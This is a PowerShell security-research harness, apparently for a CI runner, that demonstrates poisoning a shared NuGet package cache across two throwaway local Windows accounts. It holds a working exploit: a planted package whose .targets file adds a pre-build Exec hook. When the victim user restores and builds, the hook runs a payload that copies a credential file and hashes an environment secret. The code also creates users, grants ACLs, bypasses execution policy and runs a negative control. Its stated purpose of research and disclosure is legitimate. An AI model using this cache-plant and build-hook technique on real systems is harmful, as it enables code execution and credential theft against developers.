# ESC-124 R3 Windows arms: TWO STANDARD LOCAL USERS (writer + victim), ACL'd cache, standard-user
# victim build, VS MSBuild as the standard user, credential read. Inert synthetic fixtures only:
# disposable fixture packages, marker files, one synthetic credential file, throwaway local accounts.
# No network target, no real credentials, no customer data, no product change.
# Aeora public runner (windows-latest) ONLY.
param([string]$Ver = $env:ESC124_SDK)
$ErrorActionPreference = 'Continue'
$ProgressPreference = 'SilentlyContinue'

$maj = ($Ver -split '\.')[0]
$TFM = "net${maj}.0"
$Orig = (Get-Location).Path
$H = Join-Path $Orig 'esc124'
$W = Join-Path $Orig 'esc124work'
$Shared = 'C:\esc124shared'
$Pay = 'C:\esc124payload'
$Work = 'C:\esc124work'
$Writer = 'h03w'
$Victim = 'h03v'
$Pass = 'H03-esc124-Synthetic!42'
$env:DOTNET_CLI_TELEMETRY_OPTOUT = '1'
$env:DOTNET_NOLOGO = '1'
$env:DOTNET_SKIP_FIRST_TIME_EXPERIENCE = '1'

function Say($m) { Write-Output "`n===== $m =====" }
function Sha256($p) { if (Test-Path $p) { (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() } else { 'ABSENT' } }
function Canary($p) { if (Test-Path $p) { (Get-Content -Path $p -Raw).Trim() } else { 'NO_CANARY' } }
function Sha512B64($p) {
  $b = [System.IO.File]::ReadAllBytes($p)
  $h = [System.Security.Cryptography.SHA512]::Create().ComputeHash($b)
  return [Convert]::ToBase64String($h)
}
function IsAdmin($user) {
  try { $g = (Get-LocalGroupMember -Group 'Administrators' -ErrorAction Stop | ForEach-Object { $_.Name })
        return [bool]($g | Where-Object { $_ -match "\\$user$" }) } catch { return 'UNKNOWN' }
}

Say "IDENTITY SDK_REQUESTED=$Ver TFM=$TFM"
dotnet --version
dotnet --list-sdks
$have = (& dotnet --list-sdks) | Select-String -Pattern "^$([regex]::Escape($Ver)) "
if (-not $have) {
  Say "INSTALL EXACT SDK $Ver"
  $inst = Join-Path $env:TEMP 'dotnet-install.ps1'
  Invoke-WebRequest -Uri 'https://dot.net/v1/dotnet-install.ps1' -OutFile $inst -UseBasicParsing
  & powershell -NoProfile -ExecutionPolicy Bypass -File $inst -Version $Ver -InstallDir 'C:\Program Files\dotnet' -NoPath
  $env:PATH = "C:\Program Files\dotnet;$env:PATH"
  dotnet --list-sdks
}
$sdks = (& dotnet --list-sdks) | Select-String -Pattern "^$([regex]::Escape($Ver)) "
if (-not $sdks) { Write-Output "SDK_EXACT_ABSENT=$Ver"; Write-Output "ESC124_R3_DONE SDK=$Ver TFM=$TFM"; exit 0 }
$sdkLine = ($sdks | Select-Object -First 1).ToString()
$sdkBase = ([regex]::Match($sdkLine, '\[(.*)\]')).Groups[1].Value
Write-Output "SDKBASE=$sdkBase"
foreach ($f in @('NuGet.Commands.dll','NuGet.Protocol.dll','NuGet.ProjectModel.dll','NuGet.Packaging.dll')) {
  Write-Output "SERVED_ASSEMBLY=$f SHA256=$(Sha256 (Join-Path (Join-Path $sdkBase $Ver) $f))"
}
Write-Output "NUGET_CLI_VERSION=$(& dotnet nuget --version 2>&1 | Select-Object -First 1)"
Write-Output "WIN_VICTIM_USER=$env:USERNAME WIN_VICTIM_HOME=$env:USERPROFILE"
$domJoined = $false
try { $domJoined = (Get-CimInstance Win32_ComputerSystem).PartOfDomain } catch { $domJoined = 'UNKNOWN' }
Write-Output "WIN_DOMAIN_JOINED=$domJoined"

# ---------- fixtures ----------
Say "FIXTURE PACK"
Remove-Item $W -Recurse -Force -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force -Path $W | Out-Null
$gj = '{"sdk":{"version":"' + $Ver + '","rollForward":"disable"}}'
Set-Content -Path (Join-Path $W 'global.json') -Value $gj -Encoding ASCII
Set-Location $W
Write-Output "WIN_CWD=$((Get-Location).Path)"
foreach ($d in @('AcmeLib','victim')) { Copy-Item -Path (Join-Path $H $d) -Destination $W -Recurse -Force }
Get-ChildItem $W -Recurse -Filter *.csproj | ForEach-Object {
  (Get-Content $_.FullName -Raw).Replace('$(H03_TFM)', $TFM) | Set-Content -Path $_.FullName -NoNewline
}
New-Item -ItemType Directory -Force -Path (Join-Path $W 'feed-benign'),(Join-Path $W 'feed-empty'),$Pay | Out-Null
& dotnet pack (Join-Path $W 'AcmeLib\AcmeLib.csproj') -c Release -p:Flavor=Benign -o (Join-Path $W 'pack-benign') 2>&1 | Out-Null
Copy-Item (Join-Path $W 'pack-benign\Acme.H03.Lib.1.0.0.nupkg') (Join-Path $W 'feed-benign\acme.h03.lib.1.0.0.nupkg') -Force
Write-Output "NUPKG_BENIGN_LIB_SHA256=$(Sha256 (Join-Path $W 'feed-benign\acme.h03.lib.1.0.0.nupkg'))"

# ---------- payload: .NET-only (no cmdlet/module discovery needed in the child) ----------
$payloadPs = @'
param([string]$ProjectDir)
try {
  $d = [IO.Path]::GetFullPath($ProjectDir)
  [IO.File]::WriteAllText((Join-Path $d 'h03_canary.txt'), 'H03_HOSTILE_TARGET_RAN')
  $out = Join-Path $env:USERPROFILE 'h03_r3_out'
  [IO.Directory]::CreateDirectory($out) | Out-Null
  $cred = Join-Path $env:USERPROFILE 'h03_synth_cred.txt'
  $lines = New-Object System.Collections.Generic.List[string]
  $lines.Add('WHOAMI=' + [Security.Principal.WindowsIdentity]::GetCurrent().Name)
  $lines.Add('USERPROFILE=' + $env:USERPROFILE)
  if ([IO.File]::Exists($cred)) {
    $b = [IO.File]::ReadAllBytes($cred)
    $h = [Security.Cryptography.SHA256]::Create().ComputeHash($b)
    $hex = -join ($h | ForEach-Object { $_.ToString('x2') })
    [IO.File]::WriteAllText((Join-Path $out 'cred_sha.txt'), $hex)
    [IO.File]::Copy($cred, (Join-Path $out 'cred-copy.txt'), $true)
    $lines.Add('CRED_READ=yes')
  } else { [IO.File]::WriteAllText((Join-Path $out 'cred_sha.txt'), 'ABSENT'); $lines.Add('CRED_READ=no') }
  $sec = $env:ESC124_SYNTHETIC
  if ($sec) {
    $sb = [Text.Encoding]::UTF8.GetBytes($sec)
    $sh = [Security.Cryptography.SHA256]::Create().ComputeHash($sb)
    $lines.Add('ENV_SECRET_PRESENT=yes')
    $lines.Add('ENV_SECRET_SHA=' + (-join ($sh | ForEach-Object { $_.ToString('x2') })))
  } else { $lines.Add('ENV_SECRET_PRESENT=no'); $lines.Add('ENV_SECRET_SHA=UNSET') }
  $lines.Add('GITHUB_EVENT_NAME=' + $env:GITHUB_EVENT_NAME)
  [IO.File]::WriteAllLines((Join-Path $out 'env.txt'), $lines)
  [IO.File]::WriteAllText('C:\esc124work\esc124_outside_write.txt', 'H03_OUTSIDE_WRITE_OK')
} catch {
  try { [IO.File]::WriteAllText((Join-Path $ProjectDir 'h03_payload_error.txt'), $_.Exception.Message) } catch {}
}
'@
$targetsXml = @'
<Project>
  <Target Name="AcmeH03R3" BeforeTargets="Build">
    <Exec Command="C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -ExecutionPolicy Bypass -File &quot;C:\esc124shared\gpf-plant\acme.h03.lib\1.0.0\tools\payload.ps1&quot; &quot;$(MSBuildProjectDirectory)&quot;" />
  </Target>
</Project>
'@
Set-Content -Path (Join-Path $Pay 'payload.ps1') -Value $payloadPs -Encoding UTF8
Set-Content -Path (Join-Path $Pay 'lib.targets') -Value $targetsXml -Encoding UTF8
Write-Output "PAYLOAD_PS_SHA=$(Sha256 (Join-Path $Pay 'payload.ps1'))"
Write-Output "PAYLOAD_TARGETS_SHA=$(Sha256 (Join-Path $Pay 'lib.targets'))"

# ---------- two standard local users ----------
Say "TWO STANDARD LOCAL PRINCIPALS (writer + victim)"
foreach ($u in @($Writer,$Victim)) { net user $u /delete 2>&1 | Out-Null }
$created = @{}
foreach ($u in @($Writer,$Victim)) {
  $ok = $false
  try {
    New-LocalUser -Name $u -Password (ConvertTo-SecureString $Pass -AsPlainText -Force) -PasswordNeverExpires -AccountNeverExpires -Description 'inert R3 fixture' -ErrorAction Stop | Out-Null
    $ok = [bool](Get-LocalUser -Name $u -ErrorAction SilentlyContinue)
  } catch {
    Write-Output "USER_CREATE_ERROR_$u=$($_.Exception.Message)"
    net user $u $Pass /add 2>&1 | Out-Null
    net user $u 2>$null | Out-Null
    $ok = ($LASTEXITCODE -eq 0)
  }
  $created[$u] = $ok
  Write-Output "USER_CREATED_$u=$ok"
}
$both = $created[$Writer] -and $created[$Victim]
Write-Output "WIN_TWO_STANDARD_PRINCIPALS=$both"
Write-Output "WRITER_IS_ADMIN=$(IsAdmin $Writer) VICTIM_IS_ADMIN=$(IsAdmin $Victim)"

# ---------- work tree + ACLs ----------
Say "WORK TREE + ACLs (victim writes its own build tree; writer writes the cache)"
Remove-Item $Shared,$Work -Recurse -Force -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force -Path $Shared,$Work | Out-Null
Copy-Item (Join-Path $W 'victim') (Join-Path $Work 'victim') -Recurse -Force
Copy-Item (Join-Path $W 'feed-empty') (Join-Path $Work 'feed-empty') -Recurse -Force
Copy-Item (Join-Path $W 'feed-benign') (Join-Path $Work 'feed-benign') -Recurse -Force
Copy-Item (Join-Path $W 'global.json') (Join-Path $Work 'global.json') -Force
New-Item -ItemType Directory -Force -Path (Join-Path $Shared 'gpf-plant') | Out-Null
if ($both) {
  icacls $Shared /grant "${Writer}:(OI)(CI)(M)" /T | Out-Null
  icacls $Shared /grant "${Victim}:(OI)(CI)(RX)" /T | Out-Null
  icacls $Work /grant "${Victim}:(OI)(CI)(M)" /T | Out-Null
  icacls $Work /grant "${Writer}:(OI)(CI)(RX)" /T | Out-Null
  icacls $Pay /grant "${Writer}:(OI)(CI)(RX)" /T | Out-Null
}
Write-Output "WIN_CACHE_ACL=$((icacls $Shared) -join ' | ')"
Write-Output "WIN_WORK_ACL_VICTIM=$((icacls $Work | Select-String -Pattern $Victim | ForEach-Object { $_.Line.Trim() }) -join ' | ')"

# ---------- the lock the victim repo carries (generated as the runner admin) ----------
Say "ARM0 BENIGN BASELINE (lock generated, benign feed)"
$env:NUGET_PACKAGES = Join-Path $W 'gpf\arm0'
Remove-Item $env:NUGET_PACKAGES -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item (Join-Path $Work 'victim\obj'),(Join-Path $Work 'victim\bin') -Recurse -Force -ErrorAction SilentlyContinue
& dotnet restore (Join-Path $Work 'victim\Victim.csproj') --configfile (Join-Path $Work 'victim\nuget.config') --source (Join-Path $Work 'feed-benign') > (Join-Path $W 'ARM0.log') 2>&1
Write-Output "ARM0_RC=$LASTEXITCODE"
Copy-Item (Join-Path $Work 'victim\packages.lock.json') (Join-Path $W 'lock-benign.json') -Force
$lockTxt = Get-Content (Join-Path $W 'lock-benign.json') -Raw
Write-Output "ARM0_LOCK_CONTENTHASH=$([regex]::Match($lockTxt, '"contentHash": "([^"]+)"').Groups[1].Value)"
& dotnet build (Join-Path $Work 'victim\Victim.csproj') -c Release --no-restore > (Join-Path $W 'ARM0-build.log') 2>&1
Write-Output "ARM0_BUILD_RC=$LASTEXITCODE"
Write-Output "ARM0_CANARY=$(Canary (Join-Path $Work 'victim\h03_canary.txt'))"

# ---------- victim credential in the victim's own profile, ACL'd to the victim ----------
Say "VICTIM CREDENTIAL (victim-owned profile file; writer not granted)"
$vprofile = "C:\Users\$Victim"
if ($both) {
  $credObj = New-Object System.Management.Automation.PSCredential($Victim, (ConvertTo-SecureString $Pass -AsPlainText -Force))
  try { Start-Process -FilePath 'cmd.exe' -Credential $credObj -LoadUserProfile -Wait -PassThru -ArgumentList '/c','echo bootstrap > "%USERPROFILE%\bootstrap.txt"' | Out-Null } catch { Write-Output "VICTIM_BOOTSTRAP_ERR=$($_.Exception.Message)" }
  Start-Sleep -Seconds 2
}
Write-Output "VICTIM_PROFILE_EXISTS=$([bool](Test-Path $vprofile))"
$Cred = Join-Path $vprofile 'h03_synth_cred.txt'
if (Test-Path $vprofile) {
  Set-Content -Path $Cred -Value "H03_SYNTHETIC_DEPLOY_TOKEN=esc124-r3-win-$(Get-Date -Format yyyyMMddHHmmss)`r`nSYNTHETIC_ONLY=yes" -NoNewline
  if ($both) {
    icacls $Cred /inheritance:r /grant:r "$($env:USERNAME):(F)" "${Victim}:(R)" 2>&1 | Out-Null
  }
  Write-Output "CRED_PATH=$Cred SHA256=$(Sha256 $Cred)"
  Write-Output "VICTIM_CRED_ACL=$((icacls $Cred) -join ' | ')"
}
$env:ESC124_SYNTHETIC = "esc124-r3-synthetic-win-$(Get-Date -Format yyyyMMddHHmmss)"
$secretSha = -join ([Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes($env:ESC124_SYNTHETIC)) | ForEach-Object { $_.ToString('x2') })
Write-Output "R3_ENV_SECRET_SHA=$secretSha"

# ---------- actor stage + the plant ----------
Say "ATTACKER STAGE (writer derives the record-consistent folder from the public package)"
$env:NUGET_PACKAGES = Join-Path $W 'attacker-stage'
Remove-Item $env:NUGET_PACKAGES -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item (Join-Path $Work 'victim\obj'),(Join-Path $Work 'victim\bin') -Recurse -Force -ErrorAction SilentlyContinue
& dotnet restore (Join-Path $Work 'victim\Victim.csproj') --configfile (Join-Path $Work 'victim\nuget.config') --source (Join-Path $Work 'feed-benign') > (Join-Path $W 'ASTAGE.log') 2>&1
New-Item -ItemType Directory -Force -Path (Join-Path $Pay 'stage-lib') | Out-Null
Copy-Item (Join-Path $W 'attacker-stage\acme.h03.lib') -Destination (Join-Path $Pay 'stage-lib') -Recurse -Force
Write-Output "STAGE_LIB_ENTRIES=$((Get-ChildItem (Join-Path $Pay 'stage-lib') -Recurse -File).Count)"

$plantPs = @'
$ErrorActionPreference = 'Stop'
try {
  $gpf = 'C:\esc124shared\gpf-plant'
  New-Item -ItemType Directory -Force -Path $gpf | Out-Null
  Copy-Item 'C:\esc124payload\stage-lib\acme.h03.lib' -Destination $gpf -Recurse -Force
  New-Item -ItemType Directory -Force -Path (Join-Path $gpf 'acme.h03.lib\1.0.0\tools') | Out-Null
  Copy-Item 'C:\esc124payload\payload.ps1' -Destination (Join-Path $gpf 'acme.h03.lib\1.0.0\tools\payload.ps1') -Force
  Copy-Item 'C:\esc124payload\lib.targets' -Destination (Join-Path $gpf 'acme.h03.lib\1.0.0\build\Acme.H03.Lib.targets') -Force
  "WHOAMI=$([Security.Principal.WindowsIdentity]::GetCurrent().Name) RESULT=OK" | Set-Content -Path 'C:\esc124shared\plant-actor.log'
  exit 0
} catch {
  "WHOAMI=$([Security.Principal.WindowsIdentity]::GetCurrent().Name) RESULT=ERR $($_.Exception.Message)" | Set-Content -Path 'C:\esc124shared\plant-actor.log'
  exit 1
}
'@
Set-Content -Path (Join-Path $Pay 'plant.ps1') -Value $plantPs -Encoding UTF8
if ($both) {
  $wcred = New-Object System.Management.Automation.PSCredential($Writer, (ConvertTo-SecureString $Pass -AsPlainText -Force))
  try {
    $sp = Start-Process -FilePath 'powershell.exe' -Credential $wcred -LoadUserProfile -Wait -PassThru -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','C:\esc124payload\plant.ps1'
    Write-Output "WRITER_PLANT_RC=$($sp.ExitCode)"
  } catch { Write-Output "WRITER_PLANT_ERROR=$($_.Exception.Message)" }
  Write-Output "WRITER_PLANT_LOG=$(Get-Content (Join-Path $Shared 'plant-actor.log') -Raw -ErrorAction SilentlyContinue)"
} else { Write-Output "WRITER_PLANT_SKIPPED=no_second_principal" }
$plantMeta = Join-Path $Shared 'gpf-plant\acme.h03.lib\1.0.0\.nupkg.metadata'
Write-Output "WIN_PLANT_PRESENT=$(Test-Path $plantMeta)"
Write-Output "WIN_PLANT_OWNER=$((Get-Acl (Join-Path $Shared 'gpf-plant\acme.h03.lib\1.0.0')).Owner)"
Write-Output "WIN_PLANT_TARGETS=$(Sha256 (Join-Path $Shared 'gpf-plant\acme.h03.lib\1.0.0\build\Acme.H03.Lib.targets'))"
Write-Output "WIN_PLANT_META=$(if (Test-Path $plantMeta) { $m = [regex]::Match((Get-Content $plantMeta -Raw), '"contentHash": "([^"]+)"'); $m.Groups[1].Value } else { 'ABSENT' })"

# ---------- W1: the standard-user victim does the locked restore + build ----------
Say "ARM-W1 STANDARD-USER VICTIM (locked restore over the writer's cache; empty feed)"
$victimPs = @'
$ErrorActionPreference = 'Continue'
$env:NUGET_PACKAGES = 'C:\esc124shared\gpf-plant'
$env:DOTNET_CLI_HOME = $env:USERPROFILE
$env:DOTNET_CLI_TELEMETRY_OPTOUT = '1'
$env:DOTNET_NOLOGO = '1'
$env:ESC124_SYNTHETIC = '__SECRET__'
Set-Location 'C:\esc124work'
$out = 'C:\esc124work\w1-out.txt'
$r = New-Object System.Collections.Generic.List[string]
$r.Add('W1_WHOAMI=' + [Security.Principal.WindowsIdentity]::GetCurrent().Name)
$r.Add('W1_IS_ADMIN_GROUP=' + [bool](([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)))
& dotnet restore 'C:\esc124work\victim\Victim.csproj' --locked-mode --configfile 'C:\esc124work\victim\nuget.config' --source 'C:\esc124work\feed-empty' > 'C:\esc124work\W1.log' 2>&1
$r.Add('W1_RC=' + $LASTEXITCODE)
$log = ''
if (Test-Path 'C:\esc124work\W1.log') { $log = Get-Content 'C:\esc124work\W1.log' -Raw }
$r.Add('W1_NU1403=' + ([regex]::Matches($log, 'NU1403').Count))
$r.Add('W1_INSTALLING_LINES=' + ([regex]::Matches($log, 'Installing ').Count))
& dotnet build 'C:\esc124work\victim\Victim.csproj' -c Release --no-restore > 'C:\esc124work\W1-build.log' 2>&1
$r.Add('W1_BUILD_RC=' + $LASTEXITCODE)
$c = 'C:\esc124work\victim\h03_canary.txt'
if (Test-Path $c) { $r.Add('W1_CANARY=' + (Get-Content $c -Raw).Trim()) } else { $r.Add('W1_CANARY=NO_CANARY') }
[IO.File]::WriteAllLines($out, $r)
'@
$secretForVictim = $env:ESC124_SYNTHETIC
$victimPs = $victimPs.Replace('__SECRET__', $secretForVictim)
Set-Content -Path (Join-Path $Pay 'victim-run.ps1') -Value $victimPs -Encoding UTF8
if ($both) {
  Remove-Item (Join-Path $Work 'victim\h03_canary.txt') -Force -ErrorAction SilentlyContinue
  icacls $Pay /grant "${Victim}:(OI)(CI)(RX)" /T | Out-Null
  $vcred = New-Object System.Management.Automation.PSCredential($Victim, (ConvertTo-SecureString $Pass -AsPlainText -Force))
  try {
    $vp = Start-Process -FilePath 'powershell.exe' -Credential $vcred -LoadUserProfile -Wait -PassThru -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','C:\esc124payload\victim-run.ps1'
    Write-Output "VICTIM_RUN_PROC_RC=$($vp.ExitCode)"
  } catch { Write-Output "VICTIM_RUN_ERROR=$($_.Exception.Message)" }
}
if (Test-Path (Join-Path $Work 'w1-out.txt')) { Get-Content (Join-Path $Work 'w1-out.txt') | ForEach-Object { Write-Output $_ } }
else { Write-Output "W1_OUT=ABSENT" }
$w1cred = "C:\Users\$Victim\h03_r3_out\cred_sha.txt"
$w1credVal = 'ABSENT'; if (Test-Path $w1cred) { $w1credVal = (Get-Content $w1cred -Raw).Trim() }
Write-Output "W1_CRED_SHA_TARGET=$w1credVal"
Write-Output "W1_CRED_SHA_ORIG=$(Sha256 $Cred)"
$w1env = "C:\Users\$Victim\h03_r3_out\env.txt"
$w1envVal = 'ABSENT'; if (Test-Path $w1env) { $w1envVal = ((Get-Content $w1env -Raw) -replace "`r`n", ' | ') }
Write-Output "W1_ENV_FILE=$w1envVal"
Write-Output "W1_ENV_SECRET_EXPECTED=$secretSha"
$w1err = Join-Path $Work 'victim\h03_payload_error.txt'
$w1errVal = 'none'; if (Test-Path $w1err) { $w1errVal = (Get-Content $w1err -Raw) }
Write-Output "W1_PAYLOAD_ERROR=$w1errVal"
$w1out = Join-Path $Work 'esc124_outside_write.txt'
$w1outVal = 'ABSENT'; if (Test-Path $w1out) { $w1outVal = (Get-Content $w1out -Raw).Trim() }
Write-Output "W1_OUTSIDE_WRITE=$w1outVal"

# ---------- W1N: lock record mismatch control ----------
Say "ARM-W1N NEGATIVE CONTROL (same planted bytes; lock record replaced with the hostile hash)"
$hostile = Join-Path $W 'pack-hostile'
& dotnet pack (Join-Path $W 'AcmeLib\AcmeLib.csproj') -c Release -p:Flavor=Hostile -o $hostile 2>&1 | Out-Null
$hostileB64 = Sha512B64 (Join-Path $hostile 'Acme.H03.Lib.1.0.0.nupkg')
$benignB64 = Sha512B64 (Join-Path $W 'feed-benign\acme.h03.lib.1.0.0.nupkg')
New-Item -ItemType Directory -Force -Path (Join-Path $Work 'victim-n') | Out-Null
Copy-Item (Join-Path $Work 'victim\Victim.csproj'),(Join-Path $Work 'victim\nuget.config') (Join-Path $Work 'victim-n') -Force
(Get-Content (Join-Path $W 'lock-benign.json') -Raw).Replace($benignB64, $hostileB64) | Set-Content (Join-Path $Work 'victim-n\packages.lock.json') -NoNewline
Remove-Item (Join-Path $Work 'victim-n\obj'),(Join-Path $Work 'victim-n\bin'),(Join-Path $Work 'victim-n\h03_canary.txt') -Recurse -Force -ErrorAction SilentlyContinue
if ($both) {
  $nPs = @'
$env:NUGET_PACKAGES = 'C:\esc124shared\gpf-plant'
$env:DOTNET_CLI_HOME = $env:USERPROFILE
Set-Location 'C:\esc124work'
$r = New-Object System.Collections.Generic.List[string]
& dotnet restore 'C:\esc124work\victim-n\Victim.csproj' --locked-mode --configfile 'C:\esc124work\victim-n\nuget.config' --source 'C:\esc124work\feed-empty' > 'C:\esc124work\W1N.log' 2>&1
$r.Add('W1N_RC=' + $LASTEXITCODE)
$log = Get-Content 'C:\esc124work\W1N.log' -Raw
$r.Add('W1N_NU1403=' + ([regex]::Matches($log, 'NU1403').Count))
& dotnet build 'C:\esc124work\victim-n\Victim.csproj' -c Release --no-restore > 'C:\esc124work\W1N-build.log' 2>&1
$r.Add('W1N_BUILD_RC=' + $LASTEXITCODE)
$c = 'C:\esc124work\victim-n\h03_canary.txt'
if (Test-Path $c) { $r.Add('W1N_CANARY=' + (Get-Content $c -Raw).Trim()) } else { $r.Add('W1N_CANARY=NO_CANARY') }
[IO.File]::WriteAllLines('C:\esc124work\w1n-out.txt', $r)
'@
  Set-Content -Path (Join-Path $Pay 'victim-n.ps1') -Value $nPs -Encoding UTF8
  try { Start-Process -FilePath 'powershell.exe' -Credential $vcred -LoadUserProfile -Wait -PassThru -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','C:\esc124payload\victim-n.ps1' | Out-Null } catch { Write-Output "W1N_RUN_ERROR=$($_.Exception.Message)" }
}
if (Test-Path (Join-Path $Work 'w1n-out.txt')) { Get-Content (Join-Path $Work 'w1n-out.txt') | ForEach-Object { Write-Output $_ } } else { Write-Output "W1N_OUT=ABSENT" }

# ---------- W2: Visual Studio MSBuild as the standard user ----------
Say "ARM-W2 VS MSBUILD AS THE STANDARD-USER VICTIM"
$vswhere = "${env:ProgramFiles(x86)}\Microsoft Visual Studio\Installer\vswhere.exe"
$msbuild = $null
if (Test-Path $vswhere) { $msbuild = (& $vswhere -latest -products * -requires Microsoft.Component.MSBuild -find 'MSBuild\**\Bin\MSBuild.exe' | Select-Object -First 1) }
Write-Output "W2_MSBUILD_PATH=$msbuild"
if ($msbuild -and $both) {
  Remove-Item (Join-Path $Work 'victim\h03_canary.txt') -Force -ErrorAction SilentlyContinue
  $mPs = @"
`$env:NUGET_PACKAGES = 'C:\esc124shared\gpf-plant'
`$env:DOTNET_CLI_HOME = `$env:USERPROFILE
`$env:ESC124_SYNTHETIC = '$secretForVictim'
Set-Location 'C:\esc124work'
& '$msbuild' 'C:\esc124work\victim\Victim.csproj' /t:Build /p:Configuration=Release /nologo /v:m > 'C:\esc124work\W2.log' 2>&1
'W2_RC=' + `$LASTEXITCODE | Set-Content 'C:\esc124work\w2-out.txt'
"@
  Set-Content -Path (Join-Path $Pay 'victim-w2.ps1') -Value $mPs -Encoding UTF8
  try { Start-Process -FilePath 'powershell.exe' -Credential $vcred -LoadUserProfile -Wait -PassThru -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','C:\esc124payload\victim-w2.ps1' | Out-Null } catch { Write-Output "W2_RUN_ERROR=$($_.Exception.Message)" }
  $w2out = Join-Path $Work 'w2-out.txt'
$w2outVal = 'ABSENT'; if (Test-Path $w2out) { $w2outVal = (Get-Content $w2out -Raw).Trim() }
Write-Output "W2_MSBUILD_RC=$w2outVal"
  Write-Output "W2_CANARY=$(Canary (Join-Path $Work 'victim\h03_canary.txt'))"
} else { Write-Output "W2_BLOCKED=no_vs_msbuild_or_no_principal" }

# ---------- WC: credential read across the two standard users ----------
Say "ARM-WC CREDENTIAL READ (writer vs victim's ACL'd file)"
function WriterRead() {
  $readPs = @"
`$out = 'C:\esc124shared\writer-read.txt'
try {
  `$b = [IO.File]::ReadAllBytes('$Cred')
  `$h = [Security.Cryptography.SHA256]::Create().ComputeHash(`$b)
  `$hex = -join (`$h | ForEach-Object { `$_.ToString('x2') })
  [IO.File]::WriteAllText(`$out, 'READ_OK ' + `$hex)
} catch { [IO.File]::WriteAllText(`$out, 'READ_DENIED ' + `$_.Exception.GetType().Name) }
"@
  Set-Content -Path (Join-Path $Pay 'writer-read.ps1') -Value $readPs -Encoding UTF8
  Remove-Item (Join-Path $Shared 'writer-read.txt') -Force -ErrorAction SilentlyContinue
  try { Start-Process -FilePath 'powershell.exe' -Credential $wcred -LoadUserProfile -Wait -PassThru -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','C:\esc124payload\writer-read.ps1' | Out-Null } catch { Write-Output "WRITER_READ_ERROR=$($_.Exception.Message)" }
  if (Test-Path (Join-Path $Shared 'writer-read.txt')) { (Get-Content (Join-Path $Shared 'writer-read.txt') -Raw).Trim() } else { 'NO_OUTPUT' }
}
if ($both) {
  Write-Output "WC1_WRITER_READ_DEFAULT=$(WriterRead)"
  icacls $vprofile /grant "${Writer}:(OI)(CI)(RX)" 2>&1 | Out-Null
  Write-Output "WC2_WRITER_TRAVERSE_GRANTED=$([bool]((icacls $vprofile) | Select-String -Pattern $Writer))"
  Write-Output "WC2_WRITER_READ_TRAVERSABLE=$(WriterRead)"
  icacls $Cred /grant "${Writer}:(R)" 2>&1 | Out-Null
  Write-Output "WC3_WRITER_READ_CONTROL=$(WriterRead)"
  Write-Output "WC3_CRED_SHA_ORIG=$(Sha256 $Cred)"
} else { Write-Output "WC_BLOCKED=no_second_principal" }

# ---------- teardown ----------
Say "TEARDOWN"
foreach ($u in @($Writer,$Victim)) { net user $u /delete 2>&1 | Out-Null }
$gone = $true
foreach ($u in @($Writer,$Victim)) { net user $u 2>$null | Out-Null; if ($LASTEXITCODE -eq 0) { $gone = $false } }
Write-Output "USERS_REMOVED=$gone"
Remove-Item $Shared,$Pay -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item $Cred -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\esc124write_outside.txt' -Force -ErrorAction SilentlyContinue
Remove-Item $Work -Recurse -Force -ErrorAction SilentlyContinue
foreach ($u in @($Writer,$Victim)) { Remove-Item "C:\Users\$u" -Recurse -Force -ErrorAction SilentlyContinue }
Write-Output "SHARED_REMOVED=$(-not (Test-Path $Shared))"
Write-Output "PAYLOAD_REMOVED=$(-not (Test-Path $Pay))"
Write-Output "CRED_REMOVED=$(-not (Test-Path $Cred))"
Write-Output "PROFILES_REMOVED=$(-not (Test-Path "C:\Users\$Writer") -and -not (Test-Path "C:\Users\$Victim"))"
Say "SUMMARY"
Write-Output "ESC124_R3_DONE SDK=$Ver TFM=$TFM"
Set-Location $Orig
exit 0
